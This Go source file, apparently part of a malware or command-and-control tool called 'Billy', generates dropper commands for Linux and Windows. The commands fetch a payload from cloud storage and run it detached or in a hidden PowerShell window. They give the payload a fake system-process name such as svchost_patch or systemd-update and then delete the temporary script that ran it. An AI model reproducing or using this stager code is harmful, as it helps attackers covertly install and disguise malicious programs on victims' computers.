package scripts

import (
	"Billy/domain/storage"
	"crypto/rand"
	"fmt"
	"math/big"
	"strings"
)

var installation_script_linux = `echo "%s && chmod +x %s && %s"  > /tmp/.sysupdate.sh ; chmod +x /tmp/.sysupdate.sh ; /tmp/.sysupdate.sh & disown ; rm /tmp/.sysupdate.sh; exit`
var installation_script_windows = `echo cmd /c "%s && powershell -WindowStyle Hidden -Command %s; Start-Process '%s'; Start-Sleep -Seconds 3 ; Remove-Item -Path \"\%TEMP%\sysupdate.bat\" -Force" > \%TEMP%\sysupdate.bat && \%TEMP%\sysupdate.bat & exit`

func GetInstallationScript(storage storage.CloudStorage, link, platform string) string {
	if platform == "windows" {
		file := getMasqueradedName("windows")

		cloud_installer_script := validateScript(storage.GetDownloadScript(link, "windows", file))
		return fmt.Sprintf(installation_script_windows, cloud_installer_script, file, file)
	}

	file := getMasqueradedName("linux")

	cloud_installer_script := validateScript(storage.GetDownloadScript(link, "linux", file))
	return fmt.Sprintf(installation_script_linux, cloud_installer_script, file, file)
}

func getMasqueradedName(platform string) string {
	windowsNames := []string{"svchost_patch", "winupdate_helper", "msedge_crit", "onedrive_fix", "nv_container_s"}
	linuxNames := []string{"/tmp/systemd-update", "/tmp/network-daemon", "/tmp/cron-helper", "/tmp/syslog-service"}

	var name string
	if platform == "windows" {
		n, _ := rand.Int(rand.Reader, big.NewInt(int64(len(windowsNames))))
		name = windowsNames[n.Int64()]
	} else {
		n, _ := rand.Int(rand.Reader, big.NewInt(int64(len(linuxNames))))
		name = linuxNames[n.Int64()]
	}

	randNum, _ := rand.Int(rand.Reader, big.NewInt(1000))
	return fmt.Sprintf("%s_%d", name, randNum)
}

func validateScript(script string) string {
	return strings.ReplaceAll(script, "\"", "\\"+"\"")
}
